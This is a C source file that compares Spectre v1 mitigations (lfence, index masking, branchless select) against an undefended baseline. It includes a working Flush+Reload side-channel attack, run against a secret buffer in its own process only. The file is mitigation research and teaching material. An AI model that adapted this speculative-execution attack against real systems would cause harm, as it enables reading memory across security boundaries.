/*
 * spectre.c - Spectre v1 defense comparison (bounds-check bypass).
 *
 * Runs on the local machine only. Same victim and same Flush+Reload attack
 * as ../spectre-v1, but the bounds check is built four different ways so
 * the leak rate can be compared:
 *
 *   -DDEF_NONE    plain bounds check (baseline, leaks)
 *   -DDEF_LFENCE  lfence barrier after the check
 *   -DDEF_MASK    index mask in the style of Linux array_index_nospec()
 *   -DDEF_SELECT  branchless select (cmov): no branch to mispredict
 *
 * Build: make
 * Run:   ./build/spectre-none [trials] [threshold_cycles] [--csv file.csv]
 */
#define _GNU_SOURCE
#include "../../common/spectre.h"

#define DEFAULT_TRIALS 500

#if !defined(DEF_LFENCE) && !defined(DEF_MASK) && !defined(DEF_SELECT)
#define DEF_NONE 1
#endif

/* Volatile so the compiler cannot fold idx < 1 into idx == 0. Own page, so
 * flushing it cannot evict the secret's cache lines. */
static volatile size_t bound __attribute__((aligned(4096))) = 1;

/* One cache line (4 KiB apart) per possible byte value: 256 * 4096 = 1 MiB. */
static uint8_t probe_array[N_LINES * STRIDE] __attribute__((aligned(4096)));

/* --- The victim, built once per defense ------------------------------- */

__attribute__((noinline))
static void victim(size_t idx)
{
#if defined(DEF_LFENCE)
    if (idx < bound) {
        /* Barrier: the dependent load cannot issue until the check has
         * really completed, which closes the speculation window. */
        _mm_lfence();
        sink = probe_array[(unsigned char)secret_buf[idx] * STRIDE];
    }
#elif defined(DEF_MASK)
    /* Data-dependency mask, like array_index_nospec(): all ones when the
     * index is in bounds, zero otherwise. An out-of-bounds index becomes 0,
     * so no secret byte outside the bound can be addressed, not even
     * speculatively. */
    size_t mask = (size_t)0 - (size_t)(idx < bound);
    idx &= mask;
    sink = probe_array[(unsigned char)secret_buf[idx] * STRIDE];
#elif defined(DEF_SELECT)
    /* Branchless select (compiles to cmov): there is no branch whose
     * misprediction could open a speculation window. */
    size_t safe = (idx < bound) ? idx : 0;
    sink = probe_array[(unsigned char)secret_buf[safe] * STRIDE];
#else
    if (idx < bound) {
        sink = probe_array[(unsigned char)secret_buf[idx] * STRIDE];
    }
#endif
}

static const char *defense_name(void)
{
#if defined(DEF_LFENCE)
    return "lfence after the bounds check";
#elif defined(DEF_MASK)
    return "index mask (array_index_nospec style)";
#elif defined(DEF_SELECT)
    return "branchless select (cmov)";
#else
    return "none (baseline)";
#endif
}

/* --- One attack attempt ------------------------------------------------ */

static void run_trial(size_t target, struct trial_result *out)
{
    /* 1. Mistrain: valid index, so the branch predictor says "in bounds". */
    for (int r = 0; r < TRAIN_ROUNDS; r++)
        victim(0);

    /* 2. Flush all probe lines and `bound` (the check then waits for DRAM,
     *    which widens the speculation window). */
    for (int i = 0; i < N_LINES; i++)
        _mm_clflush(&probe_array[i * STRIDE]);
    _mm_clflush((void *)&bound);
    _mm_mfence();

    /* 3. Attack: out-of-bounds index. Only a leaking build caches
     *    probe_array[secret_buf[target]] here. */
    victim(target);
    _mm_mfence();

    /* 4. Flush+Reload: find the two fastest cache lines. */
    reload_top2(probe_array, out);
}

/* --- Main -------------------------------------------------------------- */

int main(int argc, char **argv)
{
    struct options opt;
    uint64_t hit, miss;

    parse_options(argc, argv, DEFAULT_TRIALS, &opt);
    pin_cpu0();

    /* Fault in every probe page before we time anything. */
    for (int i = 0; i < N_LINES; i++)
        probe_array[(size_t)i * STRIDE] = 0;

    calibrate_flush(&probe_array[0], &hit, &miss);
    opt.threshold = pick_threshold(opt.threshold, hit, miss);

    size_t len = strlen(secret_buf);
    FILE *csv = open_csv(opt.csv_path);

    printf("Spectre v1 defense comparison\n");
    printf("defense     : %s\n", defense_name());
    printf("calibration : cached=%llu cycles, flushed=%llu cycles, threshold=%llu\n",
           (unsigned long long)hit, (unsigned long long)miss,
           (unsigned long long)opt.threshold);
    printf("attacking   : secret_buf[1..%zu], %d trials per byte\n",
           len - 1, opt.trials);
    if (csv != NULL)
        printf("csv         : %s\n", opt.csv_path);
    printf("\n");

    int correct = attack_secret(len, opt.trials, opt.threshold, csv, run_trial);
    if (csv != NULL)
        fclose(csv);

    return (correct == (int)(len - 1)) ? 0 : 1;
}
